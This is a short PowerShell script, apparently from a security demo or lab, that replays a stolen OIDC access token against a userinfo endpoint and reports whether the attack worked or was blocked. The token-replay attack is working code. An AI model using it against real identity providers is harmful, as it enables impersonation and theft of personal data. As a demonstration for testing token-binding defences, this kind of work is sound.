<#
.SYNOPSIS
  Attacker's view: use a stolen access token to read the victim's profile.

.EXAMPLE
  .\scripts\use-token.ps1 -Token "<access token from the loot page>"
#>
param(
  [Parameter(Mandatory)] [string] $Token
)

$envFile = Join-Path $PSScriptRoot '..\.env'
Get-Content $envFile | Where-Object { $_ -match '^\s*[^#].*=' } | ForEach-Object {
  $name, $value = $_ -split '=', 2
  Set-Variable -Name "env_$($name.Trim())" -Value $value.Trim() -Scope Script
}

$userinfo = "$env_OIDC_ISSUER/protocol/openid-connect/userinfo"
Write-Host "GET $userinfo with the stolen token"
try {
  $r = Invoke-RestMethod -Uri $userinfo -Headers @{ Authorization = "Bearer $Token" }
  Write-Host "ATTACK WORKED: the token is accepted as the victim." -ForegroundColor Red
  $r | Format-List preferred_username, email, name
} catch {
  Write-Host "ATTACK BLOCKED:" -ForegroundColor Green
  $detail = $_.ErrorDetails.Message
  if ($detail) { Write-Host $detail } else { Write-Host $_.Exception.Message }
}
